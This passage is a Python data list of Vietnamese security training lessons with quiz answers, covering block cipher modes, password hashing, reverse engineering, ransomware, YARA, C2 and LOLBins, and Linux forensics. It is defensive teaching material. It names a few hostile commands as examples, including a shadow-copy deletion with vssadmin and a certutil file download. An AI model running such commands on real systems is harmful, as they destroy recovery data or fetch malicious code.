       "ECDHE: Elliptic Curve Diffie-Hellman Ephemeral. Chữ E cuối (ephemeral) là thứ mang lại forward secrecy."),
      ("Tính chất giữ an toàn cho phiên cũ dù khoá server bị lộ sau này gọi là gì?", ["forward secrecy", "perfect forward secrecy", "pfs"],
       "TLS 1.3 bắt buộc forward secrecy bằng cách bỏ hẳn kiểu trao đổi khoá RSA tĩnh.")]),

    ("crypto", "Chế độ mã hoá khối: ECB, CBC, GCM",
     "AES chỉ mã hoá từng khối 16 byte; chế độ hoạt động quyết định cách ghép các khối. ECB mã hoá mỗi khối độc lập, nên hai khối rõ "
     "giống nhau cho ra hai khối mã giống nhau. Ảnh chú chim cánh cụt Tux mã hoá bằng ECB vẫn nhìn ra hình là ví dụ nổi tiếng.\n\n"
     "CBC trộn mỗi khối rõ với khối mã trước đó và cần vector khởi tạo (IV) ngẫu nhiên. CBC không có xác thực, nên nếu server để lộ "
     "việc padding sai hay đúng, kẻ tấn công giải được dữ liệu từng byte: tấn công padding oracle.\n\n"
     "Nên dùng chế độ có xác thực (AEAD) như GCM: vừa giữ bí mật vừa phát hiện dữ liệu bị sửa. Với GCM, tuyệt đối không dùng lại nonce "
     "với cùng một khoá.",
     [("AES mã hoá theo khối bao nhiêu byte?", ["16", "mười sáu"],
       "Khối AES luôn 128 bit, tức 16 byte; độ dài khoá (128, 192, 256 bit) là chuyện khác."),
      ("Tấn công lợi dụng việc server để lộ lỗi padding trong CBC tên là gì?", ["padding oracle", "padding oracle attack"],
       "Chỉ cần biết padding đúng hay sai, kẻ tấn công giải được bản mã mà không cần khoá. Mã hoá có xác thực chặn được kiểu này.")]),

    ("crypto", "Lưu mật khẩu cho đúng",
     "Không bao giờ lưu mật khẩu dạng rõ, và cũng đừng chỉ băm bằng MD5 hay SHA-256: các hàm này quá nhanh, GPU thử được hàng tỉ lần "
     "mỗi giây. Mật khẩu cần hàm băm chậm có chủ đích, có salt riêng cho mỗi người dùng và có tham số chi phí tăng dần theo phần cứng.\n\n"
     "Các lựa chọn được khuyến nghị: Argon2id (bản của Argon2, thuật toán thắng cuộc thi Password Hashing Competition năm 2015, tốn cả "
     "RAM lẫn CPU nên khó tăng tốc bằng GPU), scrypt, bcrypt, hoặc PBKDF2 với số vòng lặp lớn khi cần chuẩn FIPS.\n\n"
     "Thêm một lớp: pepper là bí mật dùng chung cất ngoài cơ sở dữ liệu (trong HSM hay cấu hình máy chủ), để lộ riêng database thì kẻ "
     "tấn công vẫn thiếu một mảnh.",
     [("Thuật toán nào thắng Password Hashing Competition năm 2015?", ["Argon2", "argon2id"],
       "Argon2 có ba biến thể; Argon2id là bản được OWASP khuyến nghị cho việc lưu mật khẩu."),
      ("Bí mật dùng chung cất ngoài database, trộn thêm vào mật khẩu gọi là gì?", ["pepper"],
       "Salt nằm cạnh hash trong database, còn pepper cố tình cất nơi khác để lộ database chưa đủ bẻ.")]),

    # ---------------- REVERSE ----------------
    ("reverse", "Thanh ghi, lời gọi hàm và lệnh nhảy",
     "Trên Linux x86-64, quy ước gọi hàm System V truyền 6 tham số nguyên đầu tiên qua RDI, RSI, RDX, RCX, R8, R9; giá trị trả về nằm "
     "ở RAX. Windows x64 thì chỉ 4 tham số qua RCX, RDX, R8, R9.\n\n"
     "Khi dịch ngược hàm kiểm tra mật khẩu, tìm lời gọi strcmp hoặc memcmp: tham số thứ nhất (RDI) và thứ hai (RSI) thường là chuỗi bạn "
     "nhập và chuỗi đúng. Lệnh `cmp` hoặc `test` theo sau là `je` (nhảy nếu bằng) hay `jne` (nhảy nếu khác), chính là chỗ chương trình "
     "rẽ nhánh đúng sai; đổi một lệnh nhảy là cách patch crackme kinh điển.\n\n"
     "Ghidra (do NSA phát hành, miễn phí) dịch mã máy ra mã giả C dễ đọc.",
     [("Trên Linux x86-64, giá trị trả về của hàm nằm ở thanh ghi nào?", ["RAX", "eax"],
       "RAX (hay EAX với giá trị 32 bit) giữ giá trị trả về, nên kết quả strcmp nằm ở đây ngay sau lời gọi."),
      ("Lệnh nhảy nào nhảy khi hai giá trị bằng nhau?", ["je", "jz"],
       "je (jump if equal) và jz (jump if zero) là cùng một opcode: nhảy khi cờ ZF bằng 1.")]),

    ("reverse", "Tràn bộ đệm và các lớp bảo vệ",
     "Tràn bộ đệm trên stack xảy ra khi chương trình chép dữ liệu dài hơn bộ đệm, ví dụ dùng `gets` hay `strcpy` không giới hạn. Dữ liệu "
     "tràn đè lên địa chỉ trả về đã lưu, nên khi hàm kết thúc, CPU nhảy tới nơi kẻ tấn công chọn.\n\n"
     "Có ba lớp bảo vệ chính. Stack canary: một giá trị ngẫu nhiên đặt trước địa chỉ trả về, bị đè thì chương trình tự dừng. NX (DEP "
     "trên Windows): vùng stack không được thực thi, nên không chạy thẳng shellcode trên stack. ASLR: xáo địa chỉ thư viện và stack "
     "mỗi lần chạy.\n\n"
     "Để vượt NX, kẻ tấn công ghép các mẩu lệnh có sẵn kết thúc bằng `ret`, gọi là ROP (Return-Oriented Programming). Lệnh `checksec` "
     "cho biết binary bật những bảo vệ nào.",
     [("Giá trị ngẫu nhiên đặt trước địa chỉ trả về để phát hiện tràn stack gọi là gì?", ["canary", "stack canary"],
       "Tên lấy từ chim hoàng yến trong mỏ than: chết trước để báo nguy. Canary bị đổi nghĩa là stack đã bị ghi đè."),
      ("Kỹ thuật ghép các mẩu lệnh kết thúc bằng ret để vượt NX gọi là gì?", ["ROP", "return oriented programming"],
       "ROP không cần chạy mã trên stack: nó dùng chính các đoạn mã hợp lệ đã có trong chương trình và thư viện.")]),

    ("reverse", "Phân tích tĩnh, động và mấy công cụ rẻ nhất",
     "Phân tích tĩnh là đọc chương trình mà không chạy: xem chuỗi, bảng import, dịch ngược. Phân tích động là chạy chương trình trong "
     "môi trường cô lập rồi quan sát.\n\n"
     "Với crackme đơn giản trên Linux, thử theo thứ tự rẻ nhất: `strings` để tìm chuỗi đọc được, rồi ltrace để theo dõi lời gọi thư "
     "viện. Nếu chương trình so mật khẩu bằng strcmp, ltrace in ra cả hai chuỗi đang được so, lộ luôn mật khẩu. Còn strace theo dõi "
     "system call như open, read, connect.\n\n"
     "Khi cần đi từng lệnh, dùng gdb (kèm pwndbg hoặc GEF cho dễ nhìn): đặt breakpoint bằng `break`, chạy bằng `run`, xem thanh ghi bằng "
     "`info registers`.",
     [("Công cụ nào theo dõi lời gọi thư viện và lộ chuỗi đang so bằng strcmp?", ["ltrace"],
       "ltrace móc vào các hàm thư viện động như strcmp, malloc, printf và in tham số của chúng."),
      ("Công cụ nào theo dõi system call?", ["strace"],
       "strace cho thấy chương trình mở file nào, kết nối đi đâu, rất hữu ích khi phân tích mã độc trên Linux.")]),

    # ---------------- MALWARE ----------------
    ("malware", "Ransomware hiện đại: tống tiền kép và RaaS",
     "Ransomware hiện đại gần như luôn tống tiền kép (double extortion): trước khi mã hoá, nhóm tấn công lấy cắp dữ liệu, rồi doạ công "
     "bố trên trang rò rỉ nếu nạn nhân không trả tiền. Vì vậy chỉ có bản sao lưu thôi là chưa đủ.\n\n"
     "Nhiều nhóm hoạt động theo mô hình RaaS (Ransomware-as-a-Service): nhóm lõi viết mã độc và vận hành hạ tầng, các affiliate đi xâm "
     "nhập và chia phần tiền chuộc. Đường vào phổ biến: lỗ hổng trên thiết bị biên như VPN, firewall; RDP mở ra Internet với mật khẩu "
     "yếu; và email lừa đảo.\n\n"
     "Trước khi mã hoá, chúng thường xoá shadow copy bằng `vssadmin delete shadows /all /quiet` để chặn khôi phục. Lệnh này xuất hiện "
     "trong log là tín hiệu khẩn cấp.",
     [("Mô hình nhóm lõi cho affiliate thuê mã độc tống tiền viết tắt là gì?", ["RaaS", "ransomware as a service"],
       "RaaS biến ransomware thành dịch vụ: affiliate không cần biết viết mã độc, chỉ cần biết xâm nhập."),
      ("Công cụ Windows nào bị dùng để xoá shadow copy?", ["vssadmin"],
       "vssadmin quản lý Volume Shadow Copy. Ngoài nó, kẻ tấn công còn dùng wmic shadowcopy delete hoặc wbadmin.")]),

    ("malware", "YARA: luật săn mã độc",
     "YARA nhận diện mã độc bằng luật mô tả mẫu. Mỗi luật có phần `strings` khai báo chuỗi văn bản, chuỗi hex hoặc biểu thức chính quy, "
     "và phần condition quy định khi nào luật khớp, ví dụ `2 of ($s*)` hoặc `uint16(0) == 0x5A4D`, tức file bắt đầu bằng MZ.\n\n"
     "Luật tốt dựa vào thứ khó thay đổi: chuỗi đặc trưng trong mã, cấu trúc, hằng số mã hoá; thay vì hash của cả file, vì chỉ cần đổi một "
     "byte là hash khác hẳn.\n\n"
     "Nhiều dịch vụ như VirusTotal cho chạy luật YARA để săn mẫu mới. Trong ứng cứu sự cố, quét bộ nhớ và ổ đĩa bằng luật YARA giúp tìm "
     "các máy khác cùng nhiễm một họ mã độc.",
     [("Phần nào của luật YARA quy định khi nào luật khớp?", ["condition"],
       "condition là biểu thức logic dùng các chuỗi đã khai báo, kích thước file, giá trị ở vị trí nhất định…"),
      ("Giá trị 0x5A4D ứng với hai ký tự nào ở đầu file?", ["MZ"],
       "x86 lưu little-endian nên 0x5A4D đọc ra byte 4D 5A, tức MZ: chữ ký của file thực thi Windows.")]),

    ("malware", "C2, beaconing và LOLBins",
     "Sau khi lây nhiễm, mã độc liên lạc với máy chủ điều khiển (C2, command and control) để nhận lệnh. Kiểu phổ biến là beaconing: cứ "
     "sau một khoảng thời gian lại gọi về, kèm độ lệch ngẫu nhiên gọi là jitter để bớt lộ. Trong lưu lượng mạng, các kết nối đều đặn tới "
     "cùng một đích là dấu hiệu đáng ngờ.\n\n"
     "Để né phát hiện, kẻ tấn công dùng LOLBins (Living Off the Land Binaries): chương trình hợp pháp có sẵn của Windows như certutil, "
     "mshta, rundll32, powershell để tải và chạy mã. Ví dụ `certutil -urlcache -f http://... a.exe` vốn là công cụ chứng chỉ nhưng tải "
     "được file.\n\n"
     "Dự án LOLBAS liệt kê các binary như vậy cùng cách phát hiện.",
     [("Độ lệch ngẫu nhiên thêm vào chu kỳ beacon gọi là gì?", ["jitter"],
       "Jitter làm khoảng cách giữa các lần gọi về không đều, nhưng thống kê trên nhiều giờ vẫn lộ ra nhịp đều đặn."),
      ("Công cụ chứng chỉ có sẵn của Windows nào hay bị lạm dụng để tải file?", ["certutil"],
       "certutil -urlcache tải file từ Internet; nó cũng hay bị dùng để giải mã Base64 bằng -decode.")]),

    # ---------------- LINUX ----------------
    ("linux", "Quyền file Linux và /etc/shadow",
     "Mỗi file Linux có quyền cho ba nhóm: chủ sở hữu, nhóm và người khác. Mỗi nhóm có ba bit: đọc r = 4, ghi w = 2, thực thi x = 1. "
     "Cộng lại ra một chữ số bát phân: 7 là rwx, 6 là rw-, 5 là r-x, 4 là r--. Vậy `chmod 640 file` nghĩa là chủ đọc ghi, nhóm chỉ đọc, "
     "người khác không có quyền gì.\n\n"
     "File /etc/shadow chứa hash mật khẩu nên chỉ root (và nhóm shadow) đọc được, còn /etc/passwd ai cũng đọc được vì chỉ chứa thông tin "
     "tài khoản. Nếu người thường ghi được /etc/passwd, kẻ tấn công có thể thêm một dòng tài khoản UID 0 và thành root.\n\n"
     "Thư mục /tmp có sticky bit (chữ t ở cuối, như drwxrwxrwt): ai cũng ghi được nhưng chỉ xoá được file của mình.",
     [("Quyền rw- viết dạng số là mấy?", ["6", "sáu"],
       "r = 4 cộng w = 2 bằng 6. Quyền 600 cho file khoá SSH riêng là ví dụ hay gặp."),
      ("File nào chứa hash mật khẩu người dùng?", ["/etc/shadow", "etc/shadow", "shadow"],
       "/etc/shadow chỉ root đọc được. Đọc được nó là có thể mang hash đi bẻ offline.")]),

    ("linux", "Điều tra đăng nhập SSH",
     "Khi điều tra một máy chủ Linux, đăng nhập SSH là chỗ nhìn đầu tiên. Trên Debian và Ubuntu, log xác thực nằm ở /var/log/auth.log; "
     "trên RHEL và các bản tương tự là /var/log/secure. Dòng \"Failed password\" lặp lại từ một IP là dò mật khẩu; \"Accepted publickey\" "
     "cho biết ai đăng nhập bằng khoá.\n\n"
     "Trên hệ dùng systemd, `journalctl -u ssh` (hoặc `-u sshd`) xem log của dịch vụ SSH. Lệnh `last` đọc /var/log/wtmp để liệt kê các lần "
     "đăng nhập, `lastb` đọc các lần thất bại.\n\n"
     "Kiểm tra thêm `~/.ssh/authorized_keys` của từng tài khoản: kẻ tấn công rất hay thêm khoá công khai của mình vào đây để quay lại mà "
     "không cần mật khẩu.",
     [("Trên Ubuntu, log xác thực SSH nằm ở file nào?", ["/var/log/auth.log", "var/log/auth.log", "auth.log"],
       "auth.log ghi mọi lần xác thực: SSH, sudo, su. Trên RHEL tìm ở /var/log/secure."),
      ("Kẻ tấn công hay thêm khoá công khai vào file nào để quay lại?", ["authorized_keys", "~/.ssh/authorized_keys", ".ssh/authorized_keys"],
       "Mỗi dòng trong authorized_keys là một khoá được phép đăng nhập. Dòng lạ, nhất là của root, cần xoá và điều tra.")]),

    ("linux", "Cron: lịch chạy và lỗ hổng leo quyền",
     "Cron chạy lệnh theo lịch, và cũng là chỗ kẻ tấn công ưa dùng để duy trì truy cập. Mỗi dòng crontab có 5 trường thời gian: phút, giờ, "
     "ngày trong tháng, tháng, ngày trong tuần, rồi tới lệnh. `*/5 * * * *` nghĩa là cứ 5 phút một lần.\n\n"
     "Cần kiểm tra crontab của từng người dùng (`crontab -l`), file /etc/crontab và các thư mục /etc/cron.d, /etc/cron.daily… Trên hệ "
     "systemd, xem thêm timer bằng `systemctl list-timers`.\n\n"
     "Kịch bản leo quyền quen thuộc: root chạy định kỳ một script mà người thường ghi được. Chèn một dòng vào đó là lần chạy kế tiếp sẽ "
     "chạy với quyền root. Công cụ pspy theo dõi tiến trình mới mà không cần root, giúp bắt được các tác vụ chạy ngầm như vậy.",
     [("Một dòng crontab có mấy trường thời gian?", ["5", "năm"],
       "Phút, giờ, ngày, tháng, thứ. Mẹo nhớ thứ tự: từ đơn vị nhỏ tới lớn, thứ trong tuần đứng cuối."),
      ("Công cụ nào theo dõi tiến trình mới mà không cần quyền root?", ["pspy"],
       "pspy đọc /proc liên tục và theo dõi sự kiện hệ thống file, nên thấy được lệnh cron của root chạy lúc nào.")]),
]
